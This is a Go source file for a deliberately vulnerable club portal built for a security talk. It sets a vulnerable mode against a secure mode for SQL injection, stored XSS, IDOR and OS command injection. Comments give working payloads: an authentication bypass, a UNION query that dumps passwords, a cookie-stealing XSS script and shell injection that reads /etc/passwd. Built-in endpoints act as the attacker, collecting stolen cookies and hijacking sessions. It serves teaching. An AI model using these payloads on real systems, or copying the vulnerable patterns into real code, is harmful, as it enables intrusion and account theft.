// シス研ポータル（脆弱性デモ用）
//
// !!! 警告 !!!
// このアプリは LT で脆弱性を解説するために「わざと」脆弱に作っています。
// 絶対にインターネットへ公開しないでください。ローカル（127.0.0.1）でのみ動かしてください。
//
// 画面右上のスイッチで「脆弱モード」と「安全モード」を切り替えられます。
// 各ハンドラには VULNERABLE / SECURE の両方の実装を並べてあるので、
// スライドにコードをそのまま貼って比較できます。
package main

import (
	"context"
	"crypto/rand"
	"database/sql"
	"embed"
	"encoding/hex"
	"fmt"
	"html/template"
	"log"
	"net"
	"net/http"
	"os"
	"os/exec"
	"strconv"
	"strings"
	"sync"
	"time"

	_ "modernc.org/sqlite"
)

//go:embed templates/*.html
var templateFS embed.FS

const sessionCookie = "session"

// ---------------------------------------------------------------------------
// デモ用のグローバル状態（本物のアプリでは絶対にやらない）
// ---------------------------------------------------------------------------
type Session struct {
	UserID   int
	Username string
	Flashes  []string
}

type Stolen struct {
	Time string
	Data string
}

var (
	mu         sync.Mutex
	vulnerable = true
	sessions   = map[string]*Session{}
	stolen     []Stolen

	db *sql.DB
)

func isVuln() bool {
	mu.Lock()
	defer mu.Unlock()
	return vulnerable
}

// ---------------------------------------------------------------------------
// DB
// ---------------------------------------------------------------------------
func initDB() {
	stmts := []string{
		`DROP TABLE IF EXISTS users`,
		`DROP TABLE IF EXISTS posts`,
		`CREATE TABLE users (
			id       INTEGER PRIMARY KEY,
			username TEXT UNIQUE NOT NULL,
			password TEXT NOT NULL,   -- 平文保存（これもダメな例）
			role     TEXT NOT NULL,
			memo     TEXT NOT NULL    -- 本人だけが見られるはずの秘密メモ
		)`,
		`CREATE TABLE posts (
			id         INTEGER PRIMARY KEY,
			author     TEXT NOT NULL,
			body       TEXT NOT NULL,
			created_at TEXT NOT NULL
		)`,
	}
	for _, s := range stmts {
		must(db.Exec(s))
	}
	users := [][]any{
		{1, "admin", "S1sKen!2026#super", "部長", "部室サーバーの root パスワードは付箋に書いてモニターに貼ってある"},
		{2, "ob_kaicho", "ob-pass-1998", "OB会長", "次回OB会の差し入れ予算: 3万円（現役には内緒）"},
		{3, "alice", "alice123", "現役部員", "工科展の展示、まだ何も作ってない"},
		{4, "bob", "bob456", "現役部員", "サークル内ハッカソンの賞品のSwitch、実は自分が欲しい"},
	}
	for _, u := range users {
		must(db.Exec(`INSERT INTO users (id, username, password, role, memo) VALUES (?, ?, ?, ?, ?)`, u...))
	}
	now := nowStr()
	posts := [][]any{
		{"admin", "今週金曜は LT 会です！飛び入り歓迎。", now},
		{"alice", "部室のラズパイ、誰か電源抜きました？", now},
		{"ob_kaicho", "OB会の日程調整はこちらに書き込んでください。", now},
	}
	for _, p := range posts {
		must(db.Exec(`INSERT INTO posts (author, body, created_at) VALUES (?, ?, ?)`, p...))
	}
}

func must(_ sql.Result, err error) {
	if err != nil {
		log.Fatal(err)
	}
}

func nowStr() string { return time.Now().Format("2006-01-02 15:04") }

// ---------------------------------------------------------------------------
// セッション（メモリ上に保存。Cookie にはランダムな ID だけを入れる）
// ---------------------------------------------------------------------------
func newSessionID() string {
	b := make([]byte, 16)
	_, _ = rand.Read(b)
	return hex.EncodeToString(b)
}

func setSessionCookie(w http.ResponseWriter, id string) {
	http.SetCookie(w, &http.Cookie{
		Name:  sessionCookie,
		Value: id,
		Path:  "/",
		// 脆弱モードでは JavaScript から Cookie を読めてしまう（HttpOnly 無効）
		HttpOnly: !isVuln(),
		SameSite: http.SameSiteLaxMode,
	})
}

func getSession(r *http.Request) (string, *Session) {
	c, err := r.Cookie(sessionCookie)
	if err != nil {
		return "", nil
	}
	mu.Lock()
	defer mu.Unlock()
	return c.Value, sessions[c.Value]
}

// セッションが無ければ作る（フラッシュメッセージ用）
func ensureSession(w http.ResponseWriter, r *http.Request) *Session {
	if _, s := getSession(r); s != nil {
		return s
	}
	id, s := newSessionID(), &Session{}
	mu.Lock()
	sessions[id] = s
	mu.Unlock()
	setSessionCookie(w, id)
	return s
}

func flash(w http.ResponseWriter, r *http.Request, msg string) {
	s := ensureSession(w, r)
	mu.Lock()
	s.Flashes = append(s.Flashes, msg)
	mu.Unlock()
}

func currentUser(r *http.Request) *Session {
	_, s := getSession(r)
	if s == nil || s.UserID == 0 {
		return nil
	}
	return s
}

// ---------------------------------------------------------------------------
// テンプレート
// ---------------------------------------------------------------------------
var pages = map[string]*template.Template{}

func loadTemplates() {
	for _, name := range []string{"index", "login", "board", "user", "ping", "evil"} {
		pages[name] = template.Must(template.ParseFS(templateFS, "templates/layout.html", "templates/"+name+".html"))
	}
}

func render(w http.ResponseWriter, r *http.Request, name string, data map[string]any) {
	if data == nil {
		data = map[string]any{}
	}
	data["Vulnerable"] = isVuln()
	if _, s := getSession(r); s != nil {
		mu.Lock()
		data["Flashes"] = s.Flashes
		s.Flashes = nil
		if s.UserID != 0 {
			data["Me"] = s.Username
			data["MyID"] = s.UserID
		}
		mu.Unlock()
	}
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	if err := pages[name].ExecuteTemplate(w, "layout", data); err != nil {
		log.Println("template:", err)
	}
}

// ---------------------------------------------------------------------------
// ミドルウェア
// ---------------------------------------------------------------------------
func middleware(next http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if !isVuln() {
			// 安全モードでは CSP でインラインスクリプトをブロック（XSS の多層防御）
			w.Header().Set("Content-Security-Policy",
				"default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self'")
		}
		// モード切替を既存の Cookie にも即反映させるため、毎回 Cookie を再発行する
		if id, s := getSession(r); s != nil {
			setSessionCookie(w, id)
		}
		log.Printf("%s %s", r.Method, r.URL.RequestURI())
		next.ServeHTTP(w, r)
	})
}

func loginRequired(h http.HandlerFunc) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		if currentUser(r) == nil {
			flash(w, r, "ログインしてください")
			http.Redirect(w, r, "/login?next="+r.URL.Path, http.StatusFound)
			return
		}
		h(w, r)
	}
}

// ---------------------------------------------------------------------------
// 共通ハンドラ
// ---------------------------------------------------------------------------
func handleIndex(w http.ResponseWriter, r *http.Request) {
	render(w, r, "index", nil)
}

func handleToggleMode(w http.ResponseWriter, r *http.Request) {
	mu.Lock()
	vulnerable = !vulnerable
	mu.Unlock()
	back := r.Referer()
	if back == "" {
		back = "/"
	}
	http.Redirect(w, r, back, http.StatusFound)
}

func handleReset(w http.ResponseWriter, r *http.Request) {
	initDB()
	mu.Lock()
	stolen = nil
	sessions = map[string]*Session{}
	mu.Unlock()
	http.SetCookie(w, &http.Cookie{Name: sessionCookie, Path: "/", MaxAge: -1})
	http.Redirect(w, r, "/", http.StatusFound)
}

// ---------------------------------------------------------------------------
//  1. SQL インジェクション（ログイン認証回避）
//     payload: ユーザー名に  admin' --   パスワードは何でもOK
//
// ---------------------------------------------------------------------------
func handleLogin(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		render(w, r, "login", nil)
		return
	}
	username := r.FormValue("username")
	password := r.FormValue("password")

	var (
		query    string
		row      *sql.Row
		id       int
		name     string
		errorMsg string
	)
	if isVuln() {
		// VULNERABLE: 入力値を文字列結合で SQL に埋め込んでいる
		query = fmt.Sprintf(
			"SELECT id, username FROM users WHERE username = '%s' AND password = '%s'",
			username, password)
		row = db.QueryRow(query)
	} else {
		// SECURE: プレースホルダ（パラメータ化クエリ）を使う
		query = "SELECT id, username FROM users WHERE username = ? AND password = ?"
		row = db.QueryRow(query, username, password)
	}

	switch err := row.Scan(&id, &name); {
	case err == nil:
		// ログイン成功時はセッション ID を作り直す（セッション固定攻撃対策）
		sid := newSessionID()
		mu.Lock()
		sessions[sid] = &Session{UserID: id, Username: name, Flashes: []string{name + " としてログインしました"}}
		mu.Unlock()
		setSessionCookie(w, sid)
		http.Redirect(w, r, safeNext(r.URL.Query().Get("next")), http.StatusFound)
		return
	case err == sql.ErrNoRows:
		errorMsg = "ユーザー名またはパスワードが違います"
	default:
		errorMsg = "SQL エラー: " + err.Error() // エラー詳細を表示するのもダメな例
	}
	render(w, r, "login", map[string]any{"SQL": query, "Error": errorMsg})
}

func safeNext(next string) string {
	if !strings.HasPrefix(next, "/") || strings.HasPrefix(next, "//") {
		return "/"
	}
	return next
}

func handleLogout(w http.ResponseWriter, r *http.Request) {
	if id, _ := getSession(r); id != "" {
		mu.Lock()
		delete(sessions, id)
		mu.Unlock()
	}
	http.SetCookie(w, &http.Cookie{Name: sessionCookie, Path: "/", MaxAge: -1})
	http.Redirect(w, r, "/", http.StatusFound)
}

// ---------------------------------------------------------------------------
//  2. SQL インジェクション（UNION で情報窃取） & 3. 格納型 XSS
//     検索 payload: ' UNION SELECT id, username, password, role FROM users --
//     投稿 payload: <img src=x onerror="fetch('/evil/collect?c='+document.cookie)">
//
// ---------------------------------------------------------------------------
type Post struct {
	ID        string
	Author    string
	Body      string
	BodyHTML  template.HTML
	CreatedAt string
}

func handleBoard(w http.ResponseWriter, r *http.Request) {
	if r.Method == http.MethodPost {
		body := strings.TrimSpace(r.FormValue("body"))
		if body != "" {
			if _, err := db.Exec(`INSERT INTO posts (author, body, created_at) VALUES (?, ?, ?)`,
				currentUser(r).Username, body, nowStr()); err != nil {
				log.Println(err)
			}
		}
		http.Redirect(w, r, "/board", http.StatusFound)
		return
	}

	q := r.URL.Query().Get("q")
	var (
		query string
		rows  *sql.Rows
		err   error
	)
	if isVuln() {
		// VULNERABLE: 検索語を文字列結合
		query = "SELECT id, author, body, created_at FROM posts " +
			"WHERE body LIKE '%" + q + "%' ORDER BY id DESC"
		rows, err = db.Query(query)
	} else {
		// SECURE: プレースホルダ
		query = "SELECT id, author, body, created_at FROM posts " +
			"WHERE body LIKE ? ORDER BY id DESC"
		rows, err = db.Query(query, "%"+q+"%")
	}

	data := map[string]any{"Q": q}
	if q != "" {
		data["SQL"] = query
	}
	if err != nil {
		data["Error"] = "SQL エラー: " + err.Error()
	} else {
		defer rows.Close()
		var posts []Post
		for rows.Next() {
			// UNION で何が入ってきても表示できるよう any で受ける
			var c [4]any
			if err := rows.Scan(&c[0], &c[1], &c[2], &c[3]); err != nil {
				data["Error"] = "SQL エラー: " + err.Error()
				break
			}
			body := str(c[2])
			posts = append(posts, Post{
				ID: str(c[0]), Author: str(c[1]), CreatedAt: str(c[3]),
				Body: body,
				// VULNERABLE 用: template.HTML にするとエスケープされずにそのまま出力される
				BodyHTML: template.HTML(body),
			})
		}
		data["Posts"] = posts
	}
	render(w, r, "board", data)
}

func str(v any) string {
	switch x := v.(type) {
	case nil:
		return ""
	case []byte:
		return string(x)
	default:
		return fmt.Sprint(x)
	}
}

// ---------------------------------------------------------------------------
//  4. IDOR（アクセス制御の不備）
//     /users/1 にアクセスすると他人（部長）の秘密メモが見える
//
// ---------------------------------------------------------------------------
func handleUser(w http.ResponseWriter, r *http.Request) {
	userID, err := strconv.Atoi(r.PathValue("id"))
	if err != nil {
		http.NotFound(w, r)
		return
	}

	if !isVuln() {
		// SECURE: 「ログインしているか」だけでなく「その資源を見る権限があるか」を確認
		if userID != currentUser(r).UserID {
			http.Error(w, "403 Forbidden", http.StatusForbidden)
			return
		}
	}

	// VULNERABLE: ID さえ指定すれば誰のデータでも返してしまう
	var id int
	var username, role, memo string
	err = db.QueryRow(`SELECT id, username, role, memo FROM users WHERE id = ?`, userID).
		Scan(&id, &username, &role, &memo)
	if err != nil {
		http.NotFound(w, r)
		return
	}
	render(w, r, "user", map[string]any{"ID": id, "Username": username, "Role": role, "Memo": memo})
}

// ---------------------------------------------------------------------------
//  5. OS コマンドインジェクション（サーバー管理ツール）
//     payload: 127.0.0.1; cat /etc/passwd
//     127.0.0.1; ls -la /; env
//
// ---------------------------------------------------------------------------
func handlePing(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		render(w, r, "ping", nil)
		return
	}
	host := r.FormValue("host")
	ctx, cancel := context.WithTimeout(r.Context(), 10*time.Second)
	defer cancel()

	var command, output string
	if isVuln() {
		// VULNERABLE: シェル経由で文字列結合したコマンドを実行
		command = "ping -c 2 -W 1 " + host
		out, _ := exec.CommandContext(ctx, "sh", "-c", command).CombinedOutput()
		output = string(out)
	} else {
		// SECURE: ①入力値を検証 ②シェルを介さず引数を個別に渡す
		ip := net.ParseIP(strings.TrimSpace(host))
		if ip == nil {
			output = "エラー: IP アドレスを入力してください"
		} else {
			args := []string{"-c", "2", "-W", "1", ip.String()}
			command = "ping " + strings.Join(args, " ") + "   (シェルを介さず実行)"
			out, _ := exec.CommandContext(ctx, "ping", args...).CombinedOutput()
			output = string(out)
		}
	}
	render(w, r, "ping", map[string]any{"Host": host, "Command": command, "Output": output, "Ran": true})
}

// ---------------------------------------------------------------------------
// 攻撃者サーバー役（XSS で盗んだ Cookie が届く場所）
// 本来は別ドメインですが、デモを簡単にするため同居させています
// ---------------------------------------------------------------------------
func handleEvilCollect(w http.ResponseWriter, r *http.Request) {
	mu.Lock()
	stolen = append(stolen, Stolen{Time: time.Now().Format("15:04:05"), Data: r.URL.Query().Get("c")})
	mu.Unlock()
	w.WriteHeader(http.StatusNoContent)
}

func handleEvil(w http.ResponseWriter, r *http.Request) {
	mu.Lock()
	list := make([]Stolen, len(stolen))
	for i, s := range stolen {
		list[len(stolen)-1-i] = s
	}
	mu.Unlock()
	render(w, r, "evil", map[string]any{"Stolen": list})
}

// 盗んだ Cookie を自分のブラウザにセットして成りすます
func handleEvilHijack(w http.ResponseWriter, r *http.Request) {
	var value string
	for _, part := range strings.Split(r.FormValue("cookie"), ";") {
		k, v, _ := strings.Cut(strings.TrimSpace(part), "=")
		if k == sessionCookie {
			value = v
		}
	}
	if value == "" {
		flash(w, r, "session Cookie が見つかりませんでした")
		http.Redirect(w, r, "/evil", http.StatusFound)
		return
	}
	http.SetCookie(w, &http.Cookie{Name: sessionCookie, Value: value, Path: "/"})
	http.Redirect(w, r, "/", http.StatusFound)
}

// ---------------------------------------------------------------------------
func main() {
	dbPath := os.Getenv("DB_PATH")
	if dbPath == "" {
		dbPath = "/tmp/sysken.db"
	}
	var err error
	db, err = sql.Open("sqlite", dbPath)
	if err != nil {
		log.Fatal(err)
	}
	db.SetMaxOpenConns(1)
	initDB()
	loadTemplates()

	mux := http.NewServeMux()
	mux.HandleFunc("GET /{$}", handleIndex)
	mux.HandleFunc("POST /mode", handleToggleMode)
	mux.HandleFunc("POST /reset", handleReset)
	mux.HandleFunc("/login", handleLogin)
	mux.HandleFunc("GET /logout", handleLogout)
	mux.HandleFunc("/board", loginRequired(handleBoard))
	mux.HandleFunc("GET /users/{id}", loginRequired(handleUser))
	mux.HandleFunc("/tools/ping", loginRequired(handlePing))
	mux.HandleFunc("GET /evil", handleEvil)
	mux.HandleFunc("GET /evil/collect", handleEvilCollect)
	mux.HandleFunc("POST /evil/hijack", handleEvilHijack)

	addr := os.Getenv("ADDR")
	if addr == "" {
		addr = ":8080"
	}
	log.Printf("シス研ポータル listening on %s (脆弱モード: %v)", addr, isVuln())
	log.Fatal(http.ListenAndServe(addr, middleware(mux)))
}
